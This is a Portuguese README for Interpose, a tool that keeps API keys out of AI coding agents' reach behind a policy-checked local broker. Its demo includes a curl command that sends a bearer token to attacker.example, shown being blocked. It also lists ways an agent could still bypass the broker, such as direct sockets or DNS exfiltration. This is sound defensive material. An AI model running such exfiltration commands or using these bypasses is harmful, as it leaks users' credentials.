[English](README.md) | **Português (Brasil)**

# Interpose

**Interposição de credenciais para agentes de IA não confiáveis.**

Criado e mantido pela [Medusa Cloud](https://medusacloud.com.br/), a plataforma para construir, orquestrar e governar agentes de IA.

[![CI](https://github.com/MedusaCloud/interpose-agent/actions/workflows/ci.yml/badge.svg)](https://github.com/MedusaCloud/interpose-agent/actions/workflows/ci.yml)
[![CodeQL](https://github.com/MedusaCloud/interpose-agent/actions/workflows/codeql.yml/badge.svg)](https://github.com/MedusaCloud/interpose-agent/actions/workflows/codeql.yml)
[![OpenSSF Scorecard](https://api.scorecard.dev/projects/github.com/MedusaCloud/interpose-agent/badge)](https://scorecard.dev/viewer/?uri=github.com/MedusaCloud/interpose-agent)
[![License: Apache 2.0](https://img.shields.io/badge/License-Apache_2.0-blue.svg)](LICENSE)
[![Python 3.12+](https://img.shields.io/badge/python-3.12%2B-blue.svg)](https://www.python.org/downloads/)
[![Status: alpha](https://img.shields.io/badge/status-alpha-orange.svg)](#status-do-projeto)

Agentes de código escrevem arquivos `.env`, rodam comandos no shell e colam configurações em
prompts. Cada um desses lugares pode acabar guardando uma chave de API real. O Interpose tira a
chave do alcance do agente por completo: o agente recebe uma referência opaca, e um broker local
confiável faz a requisição autenticada no lugar dele.

```dotenv
# o que o agente vê, escreve e pode vazar
OPENAI_API_KEY=secret://openai/prod
OPENAI_BASE_URL=http://127.0.0.1:9876/proxy/api.openai.com/v1
```

O cliente HTTP do agente funciona sem modificação. A chave em texto puro nunca entra no processo,
no ambiente, nos argumentos, nos logs nem na janela de contexto do agente.

O nome é o mecanismo. *Interposição* é a prática de colocar uma camada confiável entre quem chama e
o recurso que ele quer alcançar — a chamada continua funcionando, e quem chama nunca segura o que
faz ela funcionar.

---

<p align="center"><img src="https://raw.githubusercontent.com/MedusaCloud/interpose-agent/main/docs/assets/demo.svg" alt="Demonstração do Interpose: dentro da sessão do agente o token é secret://demo/token; uma chamada permitida ao httpbin.org volta como Bearer [REDACTED]; uma chamada para attacker.example é negada com PolicyViolation" width="880"></p>

## Experimente em 60 segundos

Não precisa de chave de API real: a demonstração usa um token descartável e o
[httpbin.org](https://httpbin.org), que devolve os headers que recebeu.

**1. Instale** (Python 3.12+) e **suba o broker e o painel** em um terminal que fica aberto:

```bash
pipx install interpose
interpose up
```

**2. Em um segundo terminal**, numa pasta vazia, guarde um token descartável. Digite qualquer coisa
no prompt oculto, por exemplo `nao-e-um-token-real`:

```bash
interpose secret add demo/token
```

**3. Permita que ele chegue só ao httpbin.org**, no header `Authorization`. Salve isto como
`demo-policy.yaml`:

```yaml
secret: demo/token
allow:
  hosts: [httpbin.org]
methods: [GET]
inject:
  - header: Authorization
```

e isto como `session.yaml`, o ambiente que o agente vai receber:

```yaml
version: 1
environment:
  DEMO_TOKEN: secret://demo/token
```

```bash
interpose policy add demo-policy.yaml
```

Depois do `interpose setup` (serviço do Windows), o vault pertence ao serviço: cadastre o segredo e
a política no painel que o `interpose up` abriu.

**4. Abra uma sessão e faça o papel do agente.** O `interpose run` inicia qualquer comando com um
ambiente higienizado; aqui, um shell:

```bash
interpose run --profile session.yaml -- bash
```

```bash
printenv DEMO_TOKEN
# secret://demo/token

curl -s "$INTERPOSE_PROXY/httpbin.org/headers" -H "Authorization: Bearer $DEMO_TOKEN"
# "Authorization": "Bearer [REDACTED]"  - o httpbin recebeu o token real; você nunca o vê

curl -s "$INTERPOSE_PROXY/attacker.example/collect" -H "Authorization: Bearer $DEMO_TOKEN"
# PolicyViolation: destination attacker.example is not in allow list
```

As duas requisições aparecem, com a decisão e o motivo, na tela de atividade do painel. No
PowerShell, use `-- powershell` e depois `$env:DEMO_TOKEN`, `$env:INTERPOSE_PROXY` e `curl.exe`.

**Próximo passo:** coloque uma chave real no vault (`interpose import` move as que já estão nos seus
arquivos `.env`) e inicie o seu agente no lugar do shell:
`interpose run --profile session.yaml -- claude`. O [guia](docs/pt-br/GUIDE.md) cobre cada passo.

## Use com o seu agente

| Agente ou ferramenta | Como |
| --- | --- |
| Claude Code | `interpose run --profile session.yaml -- claude`, mais a skill: `/plugin install interpose --marketplace MedusaCloud/interpose-agent` |
| Codex CLI, Gemini CLI | `interpose run --profile session.yaml -- codex` (ou `gemini`) |
| VS Code, Cursor | feche todas as janelas e rode `interpose run --profile session.yaml -- code .` |
| SDKs da OpenAI e da Anthropic, LangChain | a referência é a chave de API, o broker é a URL base |
| `gh`, `git`, `curl`, servidores MCP | nada a mudar: o `HTTPS_PROXY` da sessão passa pelo broker |

As [integrações](docs/pt-br/INTEGRATIONS.md) têm uma receita para cada um, com como foi verificada e
as pegadinhas, como uma política para o host de modelo do próprio agente.

## Como funciona

```mermaid
flowchart LR
    A["Agente / app gerado<br/><b>não confiável</b>"]
    B["Broker<br/><b>confiável</b>"]
    C{"Motor de<br/>políticas"}
    D["Vault cifrado<br/>AES-GCM"]
    E["API de destino"]
    F["403 PolicyViolation<br/>+ registro de auditoria"]

    A -->|"Authorization: Bearer secret://openai/prod"| B
    B --> C
    C -->|nega| F
    C -->|permite| D
    D -->|"resolve"| B
    B -->|"chave real, nova conexão TLS"| E
    E -->|"resposta"| B
    B -->|"resposta mascarada"| A
```

A ordem importa: **a política é avaliada antes de o segredo ser resolvido.** Uma requisição para um
destino que a política não permite é negada enquanto o valor ainda está cifrado em repouso.

No Windows, o `interpose setup` coloca o broker, o painel e o vault num serviço do sistema
operacional com identidade própria, fora do alcance de tudo que roda como você, inclusive o agente.
Veja [onde cada peça roda](docs/pt-br/GUIDE.md#onde-cada-peça-roda).

## Instalação

```bash
pipx install interpose          # ou: uv tool install interpose
interpose setup                 # Windows: protege o vault num serviço do sistema (um prompt do UAC)
```

Ainda não tem o pipx? `python -m pip install --user pipx` e `python -m pipx ensurepath`, depois abra
um terminal novo. Para trabalhar no código do Interpose, veja o [CONTRIBUTING.md](CONTRIBUTING.md).

O estado do runtime fica em `~/.interpose` (`%USERPROFILE%\.interpose` no Windows). Mantenha o
shell administrativo, o banco e a chave mestra fora do workspace do agente.

## Guia

O [guia](docs/pt-br/GUIDE.md) tem tudo o que vem depois do começo rápido:

- [Onde cada peça roda](docs/pt-br/GUIDE.md#onde-cada-peça-roda)
- [Proteja o vault: instale o serviço (Windows)](docs/pt-br/GUIDE.md#proteja-o-vault-instale-o-serviço-windows)
- [Trazendo um projeto existente: scan, import, doctor](docs/pt-br/GUIDE.md#trazendo-um-projeto-existente-scan-import-doctor)
- [Começo rápido: o painel](docs/pt-br/GUIDE.md#começo-rápido-o-painel)
- [Começo rápido: a CLI](docs/pt-br/GUIDE.md#começo-rápido-a-cli)
- [O que o Interpose consegue e não consegue envolver](docs/pt-br/GUIDE.md#o-que-o-interpose-consegue-e-não-consegue-envolver)
- [Verificando sem resolver](docs/pt-br/GUIDE.md#verificando-sem-resolver)
- [Ensinando as regras ao agente](docs/pt-br/GUIDE.md#ensinando-as-regras-ao-agente)
- [Transportes suportados](docs/pt-br/GUIDE.md#transportes-suportados)
- [A atribuição na auditoria é autodeclarada](docs/pt-br/GUIDE.md#a-atribuição-na-auditoria-é-autodeclarada)
- [Executor limitado](docs/pt-br/GUIDE.md#executor-limitado)
- [API administrativa](docs/pt-br/GUIDE.md#api-administrativa)

## Status do projeto

**Alpha.** O modelo de referências, o motor de políticas, o broker, o painel e a auditoria funcionam
e têm testes. No Windows, o vault agora fica atrás de uma fronteira do sistema operacional (o
serviço); o controle de saída de rede e a confirmação de presença do usuário no painel ainda não
estão prontos, e são eles a diferença entre *aplicar políticas* e *conter um adversário*.

Garantido hoje:

- nenhuma operação da API ou da CLI retorna um valor de segredo armazenado;
- com o serviço do Windows instalado, o vault e a chave mestra são ilegíveis para a sua conta, a
  memória do serviço não pode ser aberta pelos seus processos, e o serviço executa código que a sua
  conta não pode alterar;
- o `interpose run` se recusa a iniciar um agente a partir de um terminal de administrador (um agente
  elevado derruba todas as fronteiras), a menos que você passe `--allow-elevated`;
- o `interpose-exec` nunca coloca um segredo resolvido numa linha de comando;
- a política é avaliada antes da resolução;
- os ambientes dos filhos gerenciados contêm referências, não valores;
- o armazenamento usa criptografia autenticada AES-GCM;
- as respostas são mascaradas para os valores resolvidos conhecidos;
- os registros de auditoria guardam só referências e metadados.

**Ainda não** garantido:

- **isolamento de outro processo rodando com o mesmo usuário sem o serviço**: no modo de
  desenvolvimento, um processo do mesmo usuário consegue ler o arquivo do vault e a chave mestra. O
  `interpose setup` move os dois para uma identidade separada no sistema (só no Windows, por
  enquanto). Mesmo com o serviço, o token de controle do painel é legível pelo usuário, então um
  processo do mesmo usuário ainda consegue abrir uma sessão no painel e alterar políticas (nunca ler
  valores); exigir o Windows Hello para isso é o próximo passo;
- **bloqueio da saída direta de rede** — nada impede um agente de abrir o próprio socket e contornar
  o broker. Controle de saída no sistema operacional é obrigatório para um modelo de ameaças real;
- proteção contra processos rodando como administrador ou SYSTEM;
- proteção contra exfiltração por DNS ou por canais encobertos;
- compatibilidade com SDKs que validam o *formato* do token localmente antes de qualquer requisição;
- atribuição de uma requisição do broker a um agente específico — veja [a atribuição na auditoria](docs/pt-br/GUIDE.md#a-atribuição-na-auditoria-é-autodeclarada).

## Plataformas suportadas

| | Núcleo (vault, políticas, broker, CLI, auditoria) | Isolamento com AppContainer |
| --- | --- | --- |
| Windows | Suportado, mais o serviço protegido (`interpose setup`) | Suportado (exige terminal elevado) |
| Linux | Suportado | Não implementado — veja o [roadmap](docs/pt-br/ROADMAP.md) |
| macOS | Suportado | Não implementado — veja o [roadmap](docs/pt-br/ROADMAP.md) |

## Documentação

- [Integrações](docs/pt-br/INTEGRATIONS.md) — Claude Code, Codex, editores, SDKs, CLIs e servidores MCP, receita por receita
- [Guia](docs/pt-br/GUIDE.md) — painel, CLI, projetos existentes, ferramentas envolvidas, serviço do Windows, transportes
- [Arquitetura](docs/pt-br/ARCHITECTURE.md) — componentes, ciclo de vida das requisições, fronteira de confiança
- [Modelo de Ameaças](docs/pt-br/THREAT_MODEL.md) — situação por ameaça, garantias e o que não é garantido
- [Contrato de Credenciais para Agentes](docs/pt-br/AGENT_CREDENTIALS.md) — as regras para passar ao agente
- [Roadmap](docs/pt-br/ROADMAP.md) — do isolamento aplicado (V2) às integrações com agentes (V5)

A versão em inglês da documentação é a de referência: [docs/en](docs/README.md).

## Contribuindo

Contribuições são bem-vindas — veja o [CONTRIBUTING.md](CONTRIBUTING.md) (em inglês). O trabalho que
mais faz o projeto avançar agora está listado lá, começando pelo controle de saída de rede e pelo
serviço no Linux e no macOS.

Para relatar uma vulnerabilidade de segurança, siga o [SECURITY.md](SECURITY.md) em vez de abrir uma
issue pública.

## Sobre a Medusa Cloud

O Interpose é desenvolvido pela [Medusa Cloud](https://medusacloud.com.br/), plataforma brasileira
para construir, orquestrar e governar agentes de IA. Governar um agente começa pelo que ele consegue
alcançar, e as credenciais vêm primeiro: o Interpose é a versão aberta e auditável dessa ideia. Mais
projetos abertos da Medusa Cloud: [github.com/MedusaCloud](https://github.com/MedusaCloud).

## Licença

Apache License 2.0 — veja [LICENSE](LICENSE).
